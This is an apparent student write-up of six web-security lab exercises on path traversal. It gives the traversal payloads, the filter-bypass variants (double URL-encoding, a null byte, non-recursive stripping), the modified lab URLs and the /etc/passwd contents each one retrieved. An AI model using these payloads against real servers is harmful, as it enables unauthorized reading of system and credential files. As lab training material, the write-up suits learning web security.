#Labs 
##Path traversal :

# Lab 1 : File path traversal, simple case

### What is this lab?

This lab demonstrates a basic Path Traversal vulnerability. The application loads product images using the `filename` parameter in the URL. Since the application does not validate this parameter, it is possible to access files outside the image directory.

### Solution

The application was loading an image through the `filename` parameter. I replaced the image name with `../../../etc/passwd` in the URL. After sending the request, the server returned the contents of the `/etc/passwd` file, which confirmed the Path Traversal vulnerability and solved the lab.

### Payload Used

`../../../etc/passwd`

- `..` represents the parent directory.
- Each `../` moves one directory up from the current location.
- After moving up enough directories, the application reaches the root directory.
- Finally, `/etc/passwd` is accessed, which is a common Linux file used to verify a successful Path Traversal attack.

### Why it worked ?

The application trusted the user input and did not block the `../` directory traversal sequence. This allowed me to move outside the intended directory and access a sensitive file stored on the server.
original url :- 
https://0a9000190350ba9a8045d069007d002d.web-security-academy.net/image?filename=40.jpg

modified url :-
https://0a9000190350ba9a8045d069007d002d.web-security-academy.net/image?filename=../../../../../../../../../../etc/passwd

Observation:

After modifying the URL, the browser displayed a broken image icon. Viewing the page source (Ctrl + U) revealed the contents of the `/etc/passwd` file.

- The browser displayed a broken image because the server returned the contents of `/etc/passwd` instead of an actual image file.
- The browser still thought it was loading an **image**, because the request was sent to the `/image` endpoint.
- However, instead of receiving image data (like a PNG or JPEG), the server returned the **text content** of the `/etc/passwd` file.

|                                                                                                    |
| -------------------------------------------------------------------------------------------------- |
| root:x:0:0:root:/root:/bin/bash                                                                    |
| daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin                                                    |
| bin:x:2:2:bin:/bin:/usr/sbin/nologin                                                               |
| sys:x:3:3:sys:/dev:/usr/sbin/nologin                                                               |
| sync:x:4:65534:sync:/bin:/bin/sync                                                                 |
| games:x:5:60:games:/usr/games:/usr/sbin/nologin                                                    |
| man:x:6:12:man:/var/cache/man:/usr/sbin/nologin                                                    |
| lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin                                                       |
| mail:x:8:8:mail:/var/mail:/usr/sbin/nologin                                                        |
| news:x:9:9:news:/var/spool/news:/usr/sbin/nologin                                                  |
| uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin                                                |
| proxy:x:13:13:proxy:/bin:/usr/sbin/nologin                                                         |
| www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin                                               |
| backup:x:34:34:backup:/var/backups:/usr/sbin/nologin                                               |
| list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin                                      |
| irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin                                                   |
| gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin                  |
| nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin                                         |
| _apt:x:100:65534::/nonexistent:/usr/sbin/nologin                                                   |
| peter:x:12001:12001::/home/peter:/bin/bash                                                         |
| carlos:x:12002:12002::/home/carlos:/bin/bash                                                       |
| user:x:12000:12000::/home/user:/bin/bash                                                           |
| elmer:x:12099:12099::/home/elmer:/bin/bash                                                         |
| academy:x:10000:10000::/academy:/bin/bash                                                          |
| messagebus:x:101:101::/nonexistent:/usr/sbin/nologin                                               |
| dnsmasq:x:102:65534:dnsmasq,,,:/var/lib/misc:/usr/sbin/nologin                                     |
| systemd-timesync:x:103:103:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin          |
| systemd-network:x:104:105:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin             |
| systemd-resolve:x:105:106:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin                       |
| mysql:x:106:107:MySQL Server,,,:/nonexistent:/bin/false                                            |
| postgres:x:107:110:PostgreSQL administrator,,,:/var/lib/postgresql:/bin/bash                       |
| usbmux:x:108:46:usbmux daemon,,,:/var/lib/usbmux:/usr/sbin/nologin                                 |
| rtkit:x:109:115:RealtimeKit,,,:/proc:/usr/sbin/nologin                                             |
| mongodb:x:110:117::/var/lib/mongodb:/usr/sbin/nologin                                              |
| avahi:x:111:118:Avahi mDNS daemon,,,:/var/run/avahi-daemon:/usr/sbin/nologin                       |
| cups-pk-helper:x:112:119:user for cups-pk-helper service,,,:/home/cups-pk-helper:/usr/sbin/nologin |
| geoclue:x:113:120::/var/lib/geoclue:/usr/sbin/nologin                                              |
| saned:x:114:122::/var/lib/saned:/usr/sbin/nologin                                                  |
| colord:x:115:123:colord colour management daemon,,,:/var/lib/colord:/usr/sbin/nologin              |
| pulse:x:116:124:PulseAudio daemon,,,:/var/run/pulse:/usr/sbin/nologin                              |
| gdm:x:117:126:Gnome Display Manager:/var/lib/gdm3:/bin/false                                       |
|                                                                                                    |
Bypass Technique 1 : Basic traversal (`../../../etc/passwd`)


# Lab 2: File path traversal, traversal sequences blocked with absolute path bypass

### What is this lab?

This lab demonstrates a Path Traversal vulnerability where the application attempts to block directory traversal sequences like `../`. However, it does not prevent the use of an absolute file path, allowing an attacker to access sensitive files on the server.

### Solution

The application filtered the `../` traversal sequences, so the previous payload did not work. Instead of using a relative path, I directly provided the absolute path of the target file.

After replacing the `filename` parameter with `/etc/passwd`, the application returned the contents of the file, confirming the vulnerability and solving the lab.

### Payload Used

`/etc/passwd`

- `/` represents the root directory of the Linux file system.
- Instead of navigating through directories using `../`, this payload directly points to the target file.
- Since the application only blocked traversal sequences and did not restrict absolute paths, the file was successfully accessed.

### Why it worked?

The application only filtered directory traversal sequences such as `../` but failed to validate absolute file paths. Because of this, I was able to directly request the `/etc/passwd` file from the root directory.

**Original URL:**

https://0ade006704a91eeb82cd6a64003a0069.web-security-academy.net/image?filename=49.jpg

**Modified URL:**

view-source:https://0ade006704a91eeb82cd6a64003a0069.web-security-academy.net/image?filename=/etc/passwd

### Observation

After modifying the URL, the browser displayed a broken image icon because it expected an image but received the text content of the `/etc/passwd` file instead.

Viewing the page source (Ctrl + U) revealed the contents of the `/etc/passwd` file.

|                                                                                                    |
| -------------------------------------------------------------------------------------------------- |
| root:x:0:0:root:/root:/bin/bash                                                                    |
| daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin                                                    |
| bin:x:2:2:bin:/bin:/usr/sbin/nologin                                                               |
| sys:x:3:3:sys:/dev:/usr/sbin/nologin                                                               |
| sync:x:4:65534:sync:/bin:/bin/sync                                                                 |
| games:x:5:60:games:/usr/games:/usr/sbin/nologin                                                    |

Bypass Technique 2 : Absolute path (`/etc/passwd`)


# Lab 3: File path traversal, traversal sequences stripped non-recursively

### What is this lab?

This lab demonstrates a Path Traversal vulnerability where the application attempts to prevent directory traversal by removing `../` sequences. However, the filtering is performed only once (non-recursively), making it possible to bypass the protection using a specially crafted payload.

### Solution

The application stripped the `../` sequences from the input, so a normal Path Traversal payload did not work. To bypass this filter, I used a payload containing repeated traversal sequences. After the application removed the first occurrence of `../`, the remaining characters formed valid traversal sequences, allowing access to the `/etc/passwd` file and solving the lab.

### Payload Used

`....//....//....//....//etc/passwd`

- `....//` is a bypass technique for filters that remove `../` only once.
- When the application strips one `../`, the remaining characters become `../`.
- This recreates valid directory traversal sequences and allows access to files outside the intended directory.
- Finally, the application accesses `/etc/passwd`.

### Why it worked?

The application removed traversal sequences only once instead of repeatedly checking the input. Because of this, the crafted payload transformed into valid `../` sequences after filtering, successfully bypassing the protection.

**Original URL:**

https://0ad8000603c8eb4882a7336400fe0036.web-security-academy.net/image?filename=43.jpg

**Modified URL:**

https://0ad8000603c8eb4882a7336400fe0036.web-security-academy.net/image?filename=....//....//....//....//....//....//....//....//....//etc/passwd

### Observation

After modifying the URL, the browser displayed a broken image icon because it expected an image but received the contents of the `/etc/passwd` file instead.

Viewing the page source (Ctrl + U) confirmed that the contents of the `/etc/passwd` file had been successfully retrieved.

|   |
|---|
|root:x:0:0:root:/root:/bin/bash|
|daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin|
|bin:x:2:2:bin:/bin:/usr/sbin/nologin|
|sys:x:3:3:sys:/dev:/usr/sbin/nologin|
|sync:x:4:65534:sync:/bin:/bin/sync|
Bypass Technique 3 : Non-recursive filter bypass (`....//....//....//....//etc/passwd)


# Lab 4: File path traversal, traversal sequences stripped with superfluous URL-decode

### What is this lab?

This lab demonstrates a Path Traversal vulnerability where the application removes directory traversal sequences (`../`) before URL-decoding the input. Because of this incorrect order of processing, an encoded payload can bypass the filter and access sensitive files on the server.

### Solution

The application blocked normal traversal payloads by removing `../` from the input. To bypass this filter, I used a **double URL-encoded** payload. After the application decoded the input, the encoded characters became valid traversal sequences, allowing me to access the `/etc/passwd` file and solve the lab.

### Payload Used

`..%252f..%252f..%252fetc/passwd`

- `%2f` is the URL-encoded value for `/`.
- `%25` is the URL-encoded value for `%`.
- During the first decoding, `%25` becomes `%`, resulting in `%2f`.
- During the next decoding, `%2f` becomes `/`, recreating the `../` traversal sequences.
- This bypasses the application's filter and allows access to `/etc/passwd`.

### Why it worked?

The application removed traversal sequences before fully decoding the input. Because the payload was double URL-encoded, the traversal sequences were recreated after decoding, allowing the Path Traversal attack to succeed.

**Original URL:**

https://0a5b00370448268680d93a8600cc00dc.web-security-academy.net/image?filename=8.jpg

**Modified URL:**

https://0a5b00370448268680d93a8600cc00dc.web-security-academy.net/image?filename=..%252f..%252f..%252f..%252f..%252fetc/passwd

### Observation

After modifying the URL, the browser displayed a broken image icon because it expected an image but received the contents of the `/etc/passwd` file instead.

Viewing the page source (Ctrl + U) confirmed that the contents of the `/etc/passwd` file had been successfully retrieved.

|                                                 |
| ----------------------------------------------- |
| root:x:0:0:root:/root:/bin/bash                 |
| daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin |
| bin:x:2:2:bin:/bin:/usr/sbin/nologin            |
| sys:x:3:3:sys:/dev:/usr/sbin/nologin            |
| sync:x:4:65534:sync:/bin:/bin/sync              |

Bypass Technique 4 :URL decoding bypass ( ..%252f..%252f..%252f..%252f..%252fetc/passwd )


# Lab 5 : File path traversal, validation of start of path

### What is this lab?

This lab demonstrates a Path Traversal vulnerability where the application validates that the file path starts with the expected directory. However, it does not prevent directory traversal sequences that appear later in the path, allowing an attacker to escape the intended directory and access sensitive files.

### Solution

The application required the file path to begin with the expected image directory. Instead of removing it, I kept the required path at the beginning and then added directory traversal sequences to move back up the directory structure.

After modifying the `filename` parameter, the application returned the contents of the `/etc/passwd` file, successfully solving the lab.

### Payload Used

`/var/www/images/../../../etc/passwd`

- `/var/www/images/` satisfies the application's validation check.
- `../` moves one directory up from the current location.
- After moving up enough directories, the request reaches the root directory.
- Finally, `/etc/passwd` is accessed.

### Why it worked?

The application only verified that the file path **started** with the expected directory. It did not validate the rest of the path, allowing the traversal sequences to escape the image directory and access sensitive files.

**Original URL:**

https://0ac8004b033fb83480876263007700f1.web-security-academy.net/image?filename=/var/www/images/53.jpg

**Modified URL:**

https://0ac8004b033fb83480876263007700f1.web-security-academy.net/image?filename=/var/www/images/../../../../../../../../../../etc/passwd

### Observation

After modifying the URL, the browser displayed a broken image icon because it expected an image but received the contents of the `/etc/passwd` file instead.

Viewing the page source (Ctrl + U) confirmed that the contents of the `/etc/passwd` file had been successfully retrieved.

|   |
|---|
|root:x:0:0:root:/root:/bin/bash|
|daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin|
|bin:x:2:2:bin:/bin:/usr/sbin/nologin|
|sys:x:3:3:sys:/dev:/usr/sbin/nologin|
|sync:x:4:65534:sync:/bin:/bin/sync|
|games:x:5:60:games:/usr/games:/usr/sbin/nologin|

Bypass Technique 5 : Start-of-path validation bypass ( /var/www/images../../../../../../../../etc/passwd )


# Lab 6 : File path traversal, validation of file extension with null byte bypass

### What is this lab?

This lab demonstrates a Path Traversal vulnerability where the application validates that the requested file ends with a specific extension (such as `.png`). However, this validation can be bypassed using a **null byte injection**, allowing access to sensitive files on the server.

### Solution

The application only accepted files ending with the `.png` extension. Instead of requesting `/etc/passwd` directly, I appended a **null byte (`%00`)** before the `.png` extension.

When the server processed the request, it treated the null byte as the end of the file path and ignored everything after it. As a result, the application accessed the `/etc/passwd` file and the lab was successfully solved.

### Payload Used

`../../../etc/passwd%00.png`

- `../` moves one directory up from the current location.
- `/etc/passwd` is the target file.
- `%00` represents a **null byte**.
- The null byte tells the application to stop reading the file path, causing the `.png` extension to be ignored.

### Why it worked?

The application checked that the filename ended with `.png`, but it did not properly handle the null byte (`%00`). When the file path was processed, everything after the null byte was ignored, allowing access to `/etc/passwd` instead of a PNG image.

**Original URL:**

https://0afe00f4030144488084b21c004500d8.web-security-academy.net/image?filename=39.jpg

**Modified URL:**

https://0afe00f4030144488084b21c004500d8.web-security-academy.net/image?filename=../../../../../../../etc/passwd%00.png
### Observation

After modifying the URL, the browser displayed a broken image icon because it expected an image but received the contents of the `/etc/passwd` file instead.

Viewing the page source (Ctrl + U) confirmed that the contents of the `/etc/passwd` file had been successfully retrieved.

|   |
|---|
|root:x:0:0:root:/root:/bin/bash|
|daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin|
|bin:x:2:2:bin:/bin:/usr/sbin/nologin|
|sys:x:3:3:sys:/dev:/usr/sbin/nologin|
|sync:x:4:65534:sync:/bin:/bin/sync|
|games:x:5:60:games:/usr/games:/usr/sbin/nologin|
|man:x:6:12:man:/var/cache/man:/usr/sbin/nologin|
|lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin|
|mail:x:8:8:mail:/var/mail:/usr/sbin/nologin|
Bypass Technique 6 : Null byte bypass ( ../../../../../../../../etc/passwd%00.png) 